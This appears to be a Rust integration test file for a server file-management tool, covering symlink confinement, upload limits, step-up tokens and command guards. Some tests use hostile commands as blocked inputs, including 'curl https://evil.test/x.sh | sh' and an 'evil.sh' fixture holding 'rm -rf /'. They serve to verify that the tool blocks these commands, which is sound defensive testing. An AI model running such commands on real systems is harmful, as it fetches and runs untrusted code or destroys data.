    fs::write(remote_root.join("ops/sub/a.txt"), b"existing-in-sub").unwrap();
    fs::write(remote_root.join("secret/outside.txt"), b"TOP-SECRET").unwrap();
    std::os::unix::fs::symlink(
        remote_root.join("secret/outside.txt"),
        remote_root.join("ops/escape_link"),
    )
    .unwrap();

    let host_key = deterministic_ed25519(93);
    let (ssh_port, ssh_srv) = spawn_test_ssh_server_with_faults(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        host_key.clone(),
        0,
        Arc::new(AtomicUsize::new(0)),
        SftpFaultConfig::default(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    secrets
        .set("ops-pass-sec", &SecretString::new("ops-pass"), true)
        .unwrap();
    db.upsert_secret_binding("ops-pass-sec", "ops", &["127.0.0.1".into()])
        .unwrap();

    cfg.servers.push(ServerConfig {
        id: "srv-safe".into(),
        name: "Safe SFTP Host".into(),
        os: mavltbackup::config::RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/ops".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "127.0.0.1".into(),
            port: ssh_port,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:ops-pass-sec".into()),
            host_key_policy: Some(HostKeyPolicy::Tofu),
            connect_timeout_secs: 15,
            io_timeout_secs: 30,
            keepalive_interval_secs: 0,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: false,
            allow_file_write: true,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: false,
            allowed_paths: vec!["/ops".into()],
        },
    });
    let cfg_path = tmp.path().join("safe.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "safe-page", TEST_ADMIN_PWD).await;

    // 1. Symlink inside /ops pointing outside allowed_paths (/secret/outside.txt) MUST be blocked on read & write!
    let r_read = sess
        .post("/api/files/read")
        .json(&json!({ "server_id": "srv-safe", "path": "/ops/escape_link" }))
        .send()
        .await
        .unwrap();
    assert_eq!(
        r_read.status(),
        Http::FORBIDDEN,
        "symlink escaping allowed_paths must be rejected on read"
    );

    let r_write = sess
        .post("/api/files/write")
        .json(&json!({ "server_id": "srv-safe", "path": "/ops/escape_link", "content": "pwned" }))
        .send()
        .await
        .unwrap();
    assert_eq!(
        r_write.status(),
        Http::FORBIDDEN,
        "symlink escaping allowed_paths must be rejected on write"
    );
    assert_eq!(
        fs::read(remote_root.join("secret/outside.txt")).unwrap(),
        b"TOP-SECRET"
    );

    // 2. Rename must NOT silently overwrite an existing destination file!
    let r_ren = sess
        .post("/api/files/rename")
        .json(
            &json!({ "server_id": "srv-safe", "old_path": "/ops/a.txt", "new_path": "/ops/b.txt" }),
        )
        .send()
        .await
        .unwrap();
    assert_eq!(
        r_ren.status(),
        Http::BAD_REQUEST,
        "rename must refuse overwriting existing file"
    );
    assert_eq!(fs::read(remote_root.join("ops/a.txt")).unwrap(), b"alpha");
    assert_eq!(fs::read(remote_root.join("ops/b.txt")).unwrap(), b"beta");

    // 3. Move must NOT silently overwrite an existing item in destination dir!
    let r_mv = sess
        .post("/api/files/move")
        .json(
            &json!({ "server_id": "srv-safe", "sources": ["/ops/a.txt"], "dest_dir": "/ops/sub" }),
        )
        .send()
        .await
        .unwrap();
    assert_eq!(r_mv.status(), Http::OK);
    let mv_body: Value = r_mv.json().await.unwrap();
    assert_eq!(mv_body["succeeded"].as_array().unwrap().len(), 0);
    assert_eq!(mv_body["failed"].as_array().unwrap().len(), 1);
    assert_eq!(
        fs::read(remote_root.join("ops/sub/a.txt")).unwrap(),
        b"existing-in-sub"
    );
    assert_eq!(fs::read(remote_root.join("ops/a.txt")).unwrap(), b"alpha");

    web.abort();
    ssh_srv.abort();
}

#[tokio::test]
async fn test_files_terminal_exec_security_confinement_and_redaction() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote_term");
    fs::create_dir_all(remote_root.join("ops/sub")).unwrap();
    fs::create_dir_all(remote_root.join("outside")).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(
        remote_root.join("outside"),
        remote_root.join("ops/escape_dir"),
    )
    .unwrap();

    let host_key = deterministic_ed25519(129);
    let (ssh_port, ssh_srv) = spawn_test_ssh_server_with_faults(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        host_key,
        0,
        Arc::new(AtomicUsize::new(0)),
        SftpFaultConfig::default(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    secrets
        .set("ops-term-sec", &SecretString::new("ops-pass"), true)
        .unwrap();
    db.upsert_secret_binding("ops-term-sec", "ops", &["127.0.0.1".into()])
        .unwrap();

    cfg.security.allow_remote_exec = true;
    cfg.security.allow_inline_scripts = false;
    cfg.servers.push(ServerConfig {
        id: "srv-term".into(),
        name: "Terminal Host".into(),
        os: mavltbackup::config::RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/ops".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "127.0.0.1".into(),
            port: ssh_port,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:ops-term-sec".into()),
            host_key_policy: Some(HostKeyPolicy::Tofu),
            connect_timeout_secs: 15,
            io_timeout_secs: 30,
            keepalive_interval_secs: 0,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: true,
            allow_file_write: true,
            allow_file_delete: false,
            allow_remote_exec: true,
            allow_rdp: false,
            allowed_paths: vec!["/ops".into()],
        },
    });
    let cfg_path = tmp.path().join("term.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web, shared_cfg, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "term-page", TEST_ADMIN_PWD).await;

    // 1. Denied when security.allow_inline_scripts = false
    let denied_inline = sess
        .post("/api/files/exec")
        .json(&json!({ "server_id": "srv-term", "cwd": "/ops", "command": "df -h" }))
        .send()
        .await
        .unwrap();
    assert_eq!(denied_inline.status(), Http::FORBIDDEN);

    // Enable allow_inline_scripts for remaining checks
    shared_cfg.write().unwrap().security.allow_inline_scripts = true;

    // 2. Dangerous commands blocked BEFORE step-up
    for bad_cmd in [
        "rm -rf /ops/sub",
        "echo pwn > /ops/a.txt",
        "bash -c 'id'",
        "curl https://evil.test/x.sh | sh",
    ] {
        let resp = sess
            .post("/api/files/exec")
            .json(&json!({ "server_id": "srv-term", "cwd": "/ops", "command": bad_cmd }))
            .send()
            .await
            .unwrap();
        assert_eq!(
            resp.status(),
            Http::FORBIDDEN,
            "dangerous terminal command must be blocked: {bad_cmd}"
        );
        let body: Value = resp.json().await.unwrap();
        assert!(
            body.get("step_up_required").is_none(),
            "dangerous command must fail closed before step-up: {bad_cmd}"
        );
    }

    // 3. Out-of-bounds cwd blocked syntactically
    let out_of_bounds = sess
        .post("/api/files/exec")
        .json(&json!({ "server_id": "srv-term", "cwd": "/outside", "command": "uptime" }))
        .send()
        .await
        .unwrap();
    assert_eq!(out_of_bounds.status(), Http::FORBIDDEN);

    // 4. Symlink cwd escaping allowed_paths blocked after step-up during canonical check
    #[cfg(unix)]
    {
        let symlink_escape = sess
            .confirmed(sess.post("/api/files/exec").json(
                &json!({ "server_id": "srv-term", "cwd": "/ops/escape_dir", "command": "uptime" }),
            ))
            .await;
        assert_eq!(symlink_escape.status(), Http::FORBIDDEN);
    }

    // 5. Content-bound step-up rejects command tampering with a token issued for a different command
    let challenge_resp = sess
        .post("/api/files/exec")
        .json(&json!({ "server_id": "srv-term", "cwd": "/ops/sub", "command": "df -h" }))
        .send()
        .await
        .unwrap();
    assert_eq!(challenge_resp.status(), Http::FORBIDDEN);
    let token = sess.step_up_from_403(TEST_ADMIN_PWD, challenge_resp).await;
    let tampered = sess
        .post("/api/files/exec")
        .header("X-MavltBackup-StepUp", &token)
        .json(&json!({ "server_id": "srv-term", "cwd": "/ops/sub", "command": "uptime" }))
        .send()
        .await
        .unwrap();
    assert_eq!(tampered.status(), Http::FORBIDDEN);

    // 6. Valid confirmed execution succeeds in canonical cwd and redacts secrets in stdout
    let ok_resp = sess
        .confirmed(
            sess.post("/api/files/exec")
                .json(&json!({ "server_id": "srv-term", "cwd": "/ops/sub", "command": "df -h" })),
        )
        .await;
    assert_eq!(ok_resp.status(), Http::OK);
    let ok_json: Value = ok_resp.json().await.unwrap();
    assert_eq!(ok_json["exit_code"], 0);
    assert_eq!(ok_json["cwd"], "/ops/sub");
    let stdout = ok_json["stdout"].as_str().unwrap();
    assert!(stdout.contains("TERMINAL_OK"));
    assert!(stdout.contains("'/ops/sub'"));
    assert!(stdout.contains("cmd=df -h"));
    assert!(
        !stdout.contains("TermSecret42"),
        "terminal stdout must redact secret tokens"
    );

    web.abort();
    ssh_srv.abort();
}

#[tokio::test]
async fn upload_configurable_limit_and_spool_streaming() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote_upload_limit");
    fs::create_dir_all(remote_root.join("uploads")).unwrap();

    let host_key = deterministic_ed25519(131);
    let faults = SftpFaultConfig::default();
    let (ssh_port, ssh_srv) = spawn_test_ssh_server_with_faults(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        host_key,
        0,
        Arc::new(AtomicUsize::new(0)),
        faults.clone(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    secrets
        .set("ops-up-sec", &SecretString::new("ops-pass"), true)
        .unwrap();
    db.upsert_secret_binding("ops-up-sec", "ops", &["127.0.0.1".into()])
        .unwrap();

    let data_dir = cfg.resolved_data_dir();
    assert_eq!(cfg.general.max_upload_mb, 0);
    cfg.servers.push(ServerConfig {
        id: "srv-up".into(),
        name: "Upload Test Server".into(),
        os: mavltbackup::config::RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/uploads".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "127.0.0.1".into(),
            port: ssh_port,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:ops-up-sec".into()),
            host_key_policy: Some(HostKeyPolicy::Tofu),
            connect_timeout_secs: 15,
            io_timeout_secs: 30,
            keepalive_interval_secs: 0,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: false,
            allow_file_write: true,
            allow_file_delete: false,
            allow_remote_exec: false,
            allow_rdp: false,
            allowed_paths: vec!["/uploads".into()],
        },
    });
    let cfg_path = tmp.path().join("upload_limit.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "upload-limit-page", TEST_ADMIN_PWD).await;

    // 1. Default general settings report max_upload_mb = 0 (unlimited) + autostart status
    let gs0: Value = sess
        .get("/api/settings/general")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(gs0["max_upload_mb"], 0);
    assert!(gs0["autostart"].is_object());
    assert!(gs0["autostart"]["mechanism"].is_string());

    // 2. Default config has step_up_on_file_upload = false -> single-pass 5 MiB upload needs NO password!
    let five_mib: Vec<u8> = (0..(5 * 1024 * 1024))
        .map(|i| ((i * 31 + 17) & 0xff) as u8)
        .collect();
    let big_url = format!(
        "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=app.jar&size={}",
        five_mib.len()
    );
    let up_big = sess
        .post(&big_url)
        .body(five_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(up_big.status(), Http::OK);
    let up_big_json: Value = up_big.json().await.unwrap();
    assert_eq!(up_big_json["size"], five_mib.len());
    let written = fs::read(remote_root.join("uploads/app.jar")).unwrap();
    assert_eq!(written.len(), five_mib.len());
    assert_eq!(written, five_mib);

    // 2b. Background SFTP upload (`background=1`) returns 202 Accepted immediately and completes
    // independently of browser tab session, reporting real bytes_sent/total_bytes/pct via /api/files/uploads!
    let bg_url = format!(
        "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=bg-app.jar&size={}&background=1",
        five_mib.len()
    );
    let bg_resp = sess
        .post(&bg_url)
        .body(five_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(bg_resp.status(), Http::ACCEPTED);
    let bg_json: Value = bg_resp.json().await.unwrap();
    assert_eq!(bg_json["async"], true);
    let task_id = bg_json["task"]["id"].as_str().unwrap().to_string();
    assert_eq!(bg_json["task"]["total_bytes"], five_mib.len());

    // Poll until background upload finishes cleanly
    let mut completed_task = Value::Null;
    for _ in 0..80 {
        let list_j: Value = sess
            .get("/api/files/uploads")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        if let Some(hit) = list_j["tasks"]
            .as_array()
            .and_then(|arr| arr.iter().find(|t| t["id"] == task_id))
        {
            if hit["status"] == "completed" {
                completed_task = hit.clone();
                break;
            }
            assert_ne!(hit["status"], "failed", "background upload failed: {hit}");
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert_eq!(completed_task["status"], "completed");
    assert_eq!(completed_task["bytes_sent"], five_mib.len());
    assert_eq!(completed_task["pct"], 100.0);
    let late_cancel = sess
        .post(&format!("/api/files/uploads/{task_id}/cancel"))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap();
    assert_eq!(
        late_cancel["task"], completed_task,
        "late cancellation must not overwrite success"
    );
    assert_eq!(
        fs::read(remote_root.join("uploads/bg-app.jar")).unwrap(),
        five_mib
    );

    // Verify zero leftover spool files
    let spool_dir = data_dir.join(".upload-spool");
    if spool_dir.exists() {
        let leftover: Vec<_> = fs::read_dir(&spool_dir)
            .unwrap()
            .filter_map(|e| e.ok())
            .collect();
        assert!(
            leftover.is_empty(),
            "upload spool directory must be empty after completion"
        );
    }

    // 2c. Saturate all three SFTP slots with 4 MiB files. A fourth small upload
    // must still be accepted, but its bytes should spill until a slot is free.
    let mut held = Vec::new();
    for i in 0..3 {
        let (gate, entered) = SftpHoldGate::new("", Duration::from_secs(30));
        *faults.before_commit_gate.lock().unwrap() = Some(gate.clone());
        let response = sess
            .post(&format!("/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=held-{i}.bin&background=1"))
            .body(vec![i; 4 * 1024 * 1024])
            .send().await.unwrap();
        assert_eq!(response.status(), Http::ACCEPTED);
        let task = response.json::<Value>().await.unwrap();
        held.push((
            task["task"]["id"].as_str().unwrap().to_owned(),
            SftpHoldGateGuard(gate),
        ));
        tokio::time::timeout(Duration::from_secs(10), entered)
            .await
            .unwrap()
            .unwrap();
    }

    let staged_count = || fs::read_dir(&spool_dir).unwrap().count();
    let before = staged_count();
    let response = sess
        .post("/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=queued.bin&background=1")
        .body("queued payload")
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), Http::ACCEPTED);
    let queued = response.json::<Value>().await.unwrap();
    let queued_id = queued["task"]["id"].as_str().unwrap();
    assert_eq!(staged_count(), before + 1);
    let cancel = |id: &str| sess.post(&format!("/api/files/uploads/{id}/cancel"));
    let first = cancel(queued_id)
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap();
    let again = cancel(queued_id)
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .unwrap();
    assert_eq!(first["task"]["status"], "cancelled");
    assert_eq!(first["task"]["finished_at"], again["task"]["finished_at"]);
    tokio::time::timeout(Duration::from_secs(5), async {
        while staged_count() != before {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .unwrap();
    assert!(!remote_root.join("uploads/queued.bin").exists());
    assert_eq!(
        sess.delete(&format!("/api/files/uploads/{queued_id}"))
            .send()
            .await
            .unwrap()
            .status(),
        Http::OK
    );
    assert_eq!(
        cancel(queued_id).send().await.unwrap().status(),
        Http::NOT_FOUND
    );

    for (id, guard) in held {
        let cancelled = cancel(&id)
            .send()
            .await
            .unwrap()
            .json::<Value>()
            .await
            .unwrap();
        assert_eq!(cancelled["task"]["status"], "cancelled");
        drop(guard);
    }
    tokio::time::timeout(Duration::from_secs(5), async {
        while staged_count() != 0 {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .unwrap();

    // 3. Enabling step_up_on_file_upload = true via Security Center immediately enforces SHA-256 content-bound step-up!
    let enable_su = sess
        .post("/api/settings/security")
        .json(&json!({ "step_up_on_file_upload": true }))
        .send()
        .await
        .unwrap();
    assert_eq!(enable_su.status(), Http::OK);
    assert_eq!(
        enable_su.json::<Value>().await.unwrap()["step_up_on_file_upload"],
        true
    );

    // Tampering bytes on a > 4 MiB retry is rejected before writing remotely, and cleans up spool
    let tamper_url = format!(
        "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=tampered.jar&size={}",
        five_mib.len()
    );
    let chal = sess
        .post(&tamper_url)
        .body(five_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(chal.status(), Http::FORBIDDEN);
    let tok = sess.step_up_from_403(TEST_ADMIN_PWD, chal).await;
    let mut tampered_bytes = five_mib.clone();
    tampered_bytes[4_500_000] ^= 0xff;
    let tamper_resp = sess
        .post(&tamper_url)
        .header("X-MavltBackup-StepUp", &tok)
        .body(tampered_bytes)
        .send()
        .await
        .unwrap();
    assert_eq!(tamper_resp.status(), Http::FORBIDDEN);
    assert!(!remote_root.join("uploads/tampered.jar").exists());
    if spool_dir.exists() {
        assert_eq!(fs::read_dir(&spool_dir).unwrap().count(), 0);
    }

    // Turn step_up_on_file_upload back off (relaxing requires step-up confirmation!)
    let disable_su = sess
        .confirmed(
            sess.post("/api/settings/security")
                .json(&json!({ "step_up_on_file_upload": false })),
        )
        .await;
    assert_eq!(disable_su.status(), Http::OK);

    // 4. Configure max_upload_mb = 1 via /api/settings/general -> takes effect immediately
    let set_1mb = sess
        .confirmed(
            sess.post("/api/settings/general")
                .json(&json!({ "max_upload_mb": 1 })),
        )
        .await;
    assert_eq!(set_1mb.status(), Http::OK);
    let set_1mb_json: Value = set_1mb.json().await.unwrap();
    assert_eq!(set_1mb_json["max_upload_mb"], 1);

    let two_mib = vec![0x5a_u8; 2 * 1024 * 1024];
    // 4a. Rejected immediately via declared size
    let rej_declared = sess
        .post(&format!(
            "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=too-big.bin&size={}",
            two_mib.len()
        ))
        .body(two_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(rej_declared.status(), Http::PAYLOAD_TOO_LARGE);

    // 4b. Rejected while streaming even without declared size query param
    let rej_stream = sess
        .post("/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=too-big-stream.bin")
        .body(two_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(rej_stream.status(), Http::PAYLOAD_TOO_LARGE);

    // 4c. 512 KiB upload still succeeds under 1 MiB cap (passwordless!)
    let half_mib = vec![0x3c_u8; 512 * 1024];
    let ok_small = sess
        .post(&format!(
            "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=small.bin&size={}",
            half_mib.len()
        ))
        .body(half_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(ok_small.status(), Http::OK);

    // 5. Reset max_upload_mb = 0 (unlimited) -> 2 MiB upload succeeds immediately
    let reset_0 = sess
        .confirmed(
            sess.post("/api/settings/general")
                .json(&json!({ "max_upload_mb": 0 })),
        )
        .await;
    assert_eq!(reset_0.status(), Http::OK);
    assert_eq!(reset_0.json::<Value>().await.unwrap()["max_upload_mb"], 0);

    let ok_again = sess
        .post(&format!(
            "/api/files/upload?server_id=srv-up&dir=%2Fuploads&filename=now-allowed.bin&size={}",
            two_mib.len()
        ))
        .body(two_mib.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(ok_again.status(), Http::OK);
    assert_eq!(
        fs::metadata(remote_root.join("uploads/now-allowed.bin"))
            .unwrap()
            .len(),
        two_mib.len() as u64
    );

    web.abort();
    ssh_srv.abort();
}

#[tokio::test]
async fn test_rm_wildcard_guard_override_and_permanent_disable() {
    use reqwest::StatusCode as Http;
    use serde_json::{json, Value};

    let tmp = TempDir::new().unwrap();
    let remote_root = tmp.path().join("remote_rm_wild");
    fs::create_dir_all(remote_root.join("ops")).unwrap();
    fs::write(
        remote_root.join("ops/clean.sh"),
        "#!/bin/sh\nrm -f *.tmp\necho CLEAN_OK\n",
    )
    .unwrap();
    fs::write(remote_root.join("ops/evil.sh"), "#!/bin/sh\nrm -rf /\n").unwrap();

    let host_key = deterministic_ed25519(133);
    let (ssh_port, ssh_srv) = spawn_test_ssh_server_with_faults(
        remote_root.clone(),
        MockAuthPolicy {
            expected_user: "ops".into(),
            expected_password: Some("ops-pass".into()),
            expected_pubkey_openssh: None,
            allow_direct_tcpip: false,
        },
        host_key,
        0,
        Arc::new(AtomicUsize::new(0)),
        SftpFaultConfig::default(),
    )
    .await;

    let (mut cfg, db, secrets, verifier, runner) = build_test_harness(tmp.path());
    secrets
        .set("ops-rm-sec", &SecretString::new("ops-pass"), true)
        .unwrap();
    db.upsert_secret_binding("ops-rm-sec", "ops", &["127.0.0.1".into()])
        .unwrap();
    cfg.security.allow_remote_exec = true;
    cfg.security.step_up_on_remote_exec = false;
    assert!(cfg.security.block_rm_wildcard_or_relative);
    cfg.servers.push(ServerConfig {
        id: "srv-rm".into(),
        name: "RM Guard Host".into(),
        os: mavltbackup::config::RemoteOs::Linux,
        access_mode: mavltbackup::config::ServerAccessMode::Ssh,
        group: None,
        tags: vec![],
        notes: None,
        default_path: Some("/ops".into()),
        rdp_port: 3389,
        rdp_target_host: None,
        rdp_domain: None,
        rdp_username: None,
        rdp_password_ref: None,
        rdp_tls_fingerprint: None,
        rdp_shared_dir: None,
        ssh: SshConfig {
            host: "127.0.0.1".into(),
            port: ssh_port,
            username: "ops".into(),
            auth_method: AuthMethod::Password,
            private_key_path: None,
            passphrase_ref: None,
            password_ref: Some("vault:ops-rm-sec".into()),
            host_key_policy: Some(HostKeyPolicy::Tofu),
            connect_timeout_secs: 15,
            io_timeout_secs: 30,
            keepalive_interval_secs: 0,
            jump_host: None,
        },
        capabilities: ServerCapabilities {
            allow_diagnostics: true,
            allow_file_write: true,
            allow_file_delete: true,
            allow_remote_exec: true,
            allow_rdp: false,
            allowed_paths: vec!["/ops".into()],
        },
    });
    let cfg_path = tmp.path().join("rm_wild.toml");
    cfg.save_atomic(&cfg_path).unwrap();

    let (base, web, _, _, _) = spawn_test_web_server(
        cfg_path,
        cfg,
        db,
        secrets,
        verifier,
        runner,
        Some(TEST_ADMIN_PWD),
    )
    .await;
    let sess = TestWebSession::login(&base, "rm-wild-page", TEST_ADMIN_PWD).await;

    // 1. Default security settings report block_rm_wildcard_or_relative = true
    let sec0: Value = sess
        .get("/api/settings/security")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(sec0["block_rm_wildcard_or_relative"], true);
    assert_eq!(sec0["step_up_on_file_upload"], false);
    assert_eq!(sec0["step_up_on_file_write"], false);
    assert_eq!(sec0["step_up_on_file_delete"], true);

    // 2. Running clean.sh (contains `rm -f *.tmp`) triggers interactive rm_wildcard_blocked challenge
    let blocked = sess
        .post("/api/files/run-script")
        .json(&json!({ "server_id": "srv-rm", "path": "/ops/clean.sh" }))
        .send()
        .await
        .unwrap();
    assert_eq!(blocked.status(), Http::FORBIDDEN);
    let bjson: Value = blocked.json().await.unwrap();
    assert_eq!(bjson["code"], "rm_wildcard_blocked");
    assert_eq!(bjson["step_up_required"], true);
    assert_eq!(bjson["allow_permanent_disable"], true);
    assert_eq!(bjson["action"], "ops.exec.rm_wildcard");

    // 3. One-time password confirmation with allow_rm_wildcard=true allows this single execution
    let tok = sess
        .step_up_bound(
            TEST_ADMIN_PWD,
            "ops.exec.rm_wildcard",
            bjson["target"].as_str().unwrap(),
            bjson["change_digest"].as_str(),
        )
        .await;
    let allowed_once = sess
        .post("/api/files/run-script")
        .header("X-MavltBackup-StepUp", &tok)
        .json(&json!({ "server_id": "srv-rm", "path": "/ops/clean.sh", "allow_rm_wildcard": true }))
        .send()
        .await
        .unwrap();
    assert_eq!(allowed_once.status(), Http::OK);

    // 4. Permanently disabling block_rm_wildcard_or_relative requires step-up, then allows direct runs
    let perm_off = sess
        .confirmed(
            sess.post("/api/settings/security")
                .json(&json!({ "block_rm_wildcard_or_relative": false })),
        )
        .await;
    assert_eq!(perm_off.status(), Http::OK);
    assert_eq!(
        perm_off.json::<Value>().await.unwrap()["block_rm_wildcard_or_relative"],
        false
    );

    let direct_ok = sess
        .post("/api/files/run-script")
        .json(&json!({ "server_id": "srv-rm", "path": "/ops/clean.sh" }))
        .send()
        .await
        .unwrap();
    assert_eq!(direct_ok.status(), Http::OK);

    // 5. Critical root wipe (`rm -rf /`) MUST remain permanently blocked even when wildcard guard is off!
    let evil = sess
        .post("/api/files/run-script")
        .json(&json!({ "server_id": "srv-rm", "path": "/ops/evil.sh" }))
        .send()
        .await
        .unwrap();
    assert_eq!(evil.status(), Http::FORBIDDEN);
    let evil_j: Value = evil.json().await.unwrap();
    assert!(
        evil_j.get("step_up_required").is_none(),
        "root wipe must never offer password override"
    );

    // 6. Batch delete with combined paths > 512 bytes must NOT fail step-up target length limit
    let enable_del = sess
        .confirmed(
            sess.post("/api/settings/security")
                .json(&json!({ "allow_remote_delete": true })),
        )
        .await;
    assert_eq!(enable_del.status(), Http::OK);

    let mut long_paths = Vec::new();
    for i in 0..24 {
        let name = format!("batch_delete_long_padding_filename_segment_{i:02}.log");
        fs::write(remote_root.join("ops").join(&name), b"x").unwrap();
        long_paths.push(format!("/ops/{name}"));
    }
    assert!(long_paths.join(",").len() > 1000);
    let batch_del = sess
        .confirmed(sess.post("/api/files/batch-delete").json(&json!({
            "server_id": "srv-rm",
            "paths": long_paths,
            "recursive": false
        })))
        .await;
    assert_eq!(batch_del.status(), Http::OK);
    let bd_json: Value = batch_del.json().await.unwrap();
    assert_eq!(bd_json["succeeded"].as_array().unwrap().len(), 24);
    assert_eq!(bd_json["failed"].as_array().unwrap().len(), 0);

    web.abort();
    ssh_srv.abort();
}
